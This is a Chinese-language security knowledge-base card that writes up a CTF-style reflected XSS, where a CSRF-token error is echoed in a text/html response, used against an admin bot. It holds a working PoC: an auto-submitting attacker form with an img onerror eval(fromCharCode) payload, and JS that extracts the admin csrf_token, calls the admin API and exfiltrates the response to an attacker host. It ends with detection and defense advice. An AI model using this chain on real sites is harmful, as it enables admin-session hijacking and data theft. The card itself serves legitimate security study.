---
id: web-generic-xss-csrf-token-error-reflection-admin-bot-same-origin-token-extract
title: CSRF token 校验失败回显反射型 XSS 打 admin bot：token 原样进 text/html 的 JSON 错误串，img onerror eval(fromCharCode) 载外链 JS 同源取 token 调后台 API
type: scenario
domain: web
path: web/generic/xss
technique: csrf-token-error-reflection-xss-admin-bot-same-origin-token
tags:
- web
- xss
- reflected-xss
- admin-bot
- csrf-token
- same-origin
- firefox
- exfiltration
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1394
  verified_at: '2026-12-19T21:00:05+08:00'
  notes: '已对照原文对应 writeup 与截图 11/12 核对：view-source admin 页可见 view_uid 的 ajax 调用（/admin/handle_message.php、token: csrf_token、action 等，截图 11）、handle_message.php 的 CSRF 校验失败把 token 原样回显且 Content-Type: text/html（截图 12 响应 error 为 CSRFToken 加 img onerror=alert(1) 原样回显）、反射型 XSS、bot 用 firefox 且评论链接会被访问、onload 自动提交表单、String.fromCharCode 数字数组 eval 载外链 JS、外链 JS getcsrf() 正则 /csrf_token = "([a-z0-9]*)"/ig 同步 XHR 取 token 并用 req/send 外带均与原文一致；原文域名/外带域/内网地址在卡内以占位符代替，未抄原文 flag。卡内无比赛名/题目名/作者名/来源 URL/文章 ID/靶机 IP；domain=web 与 path 首段一致；原文未声明受影响版本，未填 affected_versions 正确；dedup duplicate 仅自身，related 的 JSONP 源码 token 与同源 iframe 读 token 卡非同链。'
url: /docs/web/generic/xss/web-generic-xss-csrf-token-error-reflection-admin-bot-same-origin-token-extract/
draft: false
kb_aliases:
- CSRF token 报错回显 XSS
- 反射型 XSS 打 admin bot
- JSON 错误串 text/html XSS
- img onerror eval fromCharCode
- 同源 JS 提取 csrf_token
---

## 一句话结论

后台接口在 CSRF token 不匹配时把提交的 token 原样拼进响应 `{"result":"","error":"CSRFToken '<token>' is not correct"}`，且响应头是 `Content-Type: text/html`——浏览器会把 JSON 当 HTML 解析。提交 `token=<img src=x onerror=eval(String.fromCharCode(...))>`，`onerror` 用 fromCharCode 现场拼出“创建 script 指向外链 http://<attack>/...”的表达式并 eval；在“评论链接有 bot 主动访问”的场景里，bot（Firefox，带管理员会话）打开攻击者页面自动提交表单 POST 到该接口即触发反射 XSS，外链 JS 以同源身份 GET 后台首页正则取 `csrf_token`，再带 token POST 后台接口把数据外带。

## 原理

- **反射点与 MIME 错配**：`handle_message.php` 的 CSRF 校验失败分支把不可信 token 拼进错误串（原文响应：`{"result":"","error":"CSRFToken '<img src=1 onerror=alert(1)>' is not correct"}`），而响应头 `Content-Type: text/html; charset=UTF-8`。HTML 解析器只看 Content-Type 不看 JSON 语法 → `<img src=1 onerror=...>` 被解析并执行，反射 XSS 成立。若响应是 `application/json` 就不会被解析成 HTML，链不成立。
- **为什么要 bot**：管理后台只在管理员会话下可用。攻击者页面向目标接口发跨站表单（不需要读 token，把 token 写成恶意 HTML 即可命中“错误回显”分支），bot 访问即执行 XSS，脚本在后台域名同源下运行（同源策略允许读页面、带 cookie 发请求）。
- **fromCharCode 载外链**：`<img onerror=eval(String.fromCharCode(...))>` 只用数字表达整段 JS（`document.body.appendChild(document.createElement('script')).src='http://<attack>/...'`），避开引号/尖括号类过滤，并把完整利用脚本作为外链加载，便于反复修改。
- **看 admin 前端找参数**：`view-source:<target>/admin/` 能看到管理后台内联 JS：`function view_uid(uid){ $.ajax({type:"POST", url:"/admin/handle_message.php", data:{"token": csrf_token, "action":"view_uid", "uid": uid}...` —— 暴露了接口、token 变量名与 action 值，为同源调用提供参数名。
- **同源脚本取 token**：外链 JS 中 `getcsrf()` 同步 XHR GET `/admin/index.php`，用正则 `/csrf_token = "([a-z0-9]*)"/ig` 从页面源码提取内联变量 `csrf_token`；拿到后用 `req()` 同步 POST `/admin/handle_message.php`（`token=…&action=view_unreads&status=…`）以管理员会话调后台接口，最后 `location.href = "http://<attack>/?data=" + escape(resp)` 把响应经导航外带。
- **bot 环境**：原文指出 bot 用 Firefox；评论里的链接会被 bot 主动访问；表单 auto-submit 用 `window.onload` + `document.getElementById('f').submit()` 在加载后立即提交。

## 触发条件

- 站点有 admin bot（会访问用户提交的评论链接）且 bot 带管理员会话。
- 后台接口在 CSRF 校验失败时把 token 原样拼进错误信息，且响应 Content-Type 为 text/html（或页面会解析这段 HTML），未做 HTML 编码。
- 管理后台把 `csrf_token` 写在页面源码/内联 JS 里可被同源脚本读到（原文正则匹配 `csrf_token = "..."`）。
- 接口允许跨站表单提交（无 SameSite=Strict、无 Origin 校验）。

## 利用步骤

1. 用 `view-source:<target>/admin/` 查看管理页源码，确认 `/admin/handle_message.php`、`token: csrf_token`、`action` 名称、`csrf_token` 变量名。
2. 在 `token` 参数填 `<img src=1 onerror=alert(1)>` 测试，响应回显并执行（原文截图响应为 `CSRFToken '<img src=1 onerror=alert(1)>' is not correct`，Content-Type text/html）。
3. 构造含自动提交表单的 HTML：`onload` 时 `document.getElementById('f').submit()`，form POST 到 `http://<target>/admin/handle_message.php`，`token` 值放 `<body><img src=x onerror=eval(String.fromCharCode(...))></body>`；字符码解码结果即 `document.body.appendChild(document.createElement('script')).src='http://<attack>/x.js'`。
4. 外链 JS：`getcsrf()` 同步 XHR GET `/admin/index.php` 正则取 `csrf_token`；`req(url, data)` 同步 XHR POST 带 token 调后台接口；`send()` 用 `location.href` 把响应外带。
5. 把 HTML 交给 bot 访问（评论链接等），收集外带响应；随后可继续用管理员身份调后台接口（例如同题的 view_unreads 注入）。

## PoC

```html
<!-- 攻击者页面：自动提交表单，token 值触发反射 XSS -->
<script>window.onload=function(){document.getElementById('f').submit()}</script>
<form method="post" action="http://<target>/admin/handle_message.php" id="f">
  <input name="token" value="<body><img src=x onerror=eval(String.fromCharCode(100,111,...))></body>">
</form>
```

```javascript
// 外链 JS（fromCharCode 解码后加载）
function req(url, data) {
  var xhr = new XMLHttpRequest();
  xhr.open("POST", url, false);
  xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
  xhr.send(data);
  return xhr.responseText;
}
function getcsrf() {
  var xhr = new XMLHttpRequest();
  xhr.open("GET", "http://<target>/admin/index.php", false);
  xhr.send();
  var res = xhr.responseText;
  return res.match(/csrf_token = "([a-z0-9]*)"/ig)[0].split('= "')[1].replace('"', '');
}
var ress = req("http://<target>/admin/handle_message.php",
    "token=" + getcsrf() + "&action=view_unreads&status=...");
location.href = "http://<attack>/?data=" + escape(ress);
```

说明：原文 form 的 action 与外链 JS 里的请求地址写的是 bot 所在内网的地址（同站点），此处用 `<target>` 代替；`String.fromCharCode(...)` 的完整数字数组较长，原文直接给出，解码结果即加载外链脚本的表达式。

## 变体与关联

- 同源 XSS 读取 CSRF token 的通用面：[[web-generic-csrf-xss-same-origin-token-iframe-bypass]]、[[web-generic-csrf-jsonp-htmlcallback-page-source-token-extract-bypass]]。
- 后台 XSS 借管理员会话调接口/写文件：[[web-generic-xss-admin-session-csrf-file-upload-edit-rce]]。
- bot 场景里 hostname 反射型 XSS 的另一种构造：[[web-generic-xss-hostname-reflection-formfeed-svg-hash-eval]]。
- 同题后续：拿到 token 后用管理员会话打 `view_unreads` 的数字型注入（status 参数无需引号，绕过 addslashes）属数字型参数 SQL 注入话题，见 [[web-generic-sqli-bluecms-adjs-ad-id-union-injection]] 一类“未加引号数字型参数使 addslashes 失效”的卡。
- 变体：若响应 Content-Type 为 application/json，可找前端把错误信息 innerHTML 的二次 sink；若 bot 开 CSP，需换 base/外链白名单域名或 JSONP。
- 边界：token 回显若做了 HTML 编码或响应为 application/json，则反射不成立；bot 若不带管理员 cookie 或访问受限域名，也打不通。

## 检测与防御

- 检测：错误信息回显请求参数；`Content-Type: text/html` 的 JSON 响应（MIME 错配）；访问日志出现 `onerror=`、`String.fromCharCode`、异常 Referer；后台页面被非同源脚本读取。
- 防御：错误信息不要回显原始 token（或做 HTML 编码）；JSON 接口统一 `Content-Type: application/json` 并加 `X-Content-Type-Options: nosniff`；CSRF token 无需回显提交值；设置 CSP 禁止内联/外链脚本；bot 采用隔离会话、不给外站链接带管理员 cookie、限制访问域名。
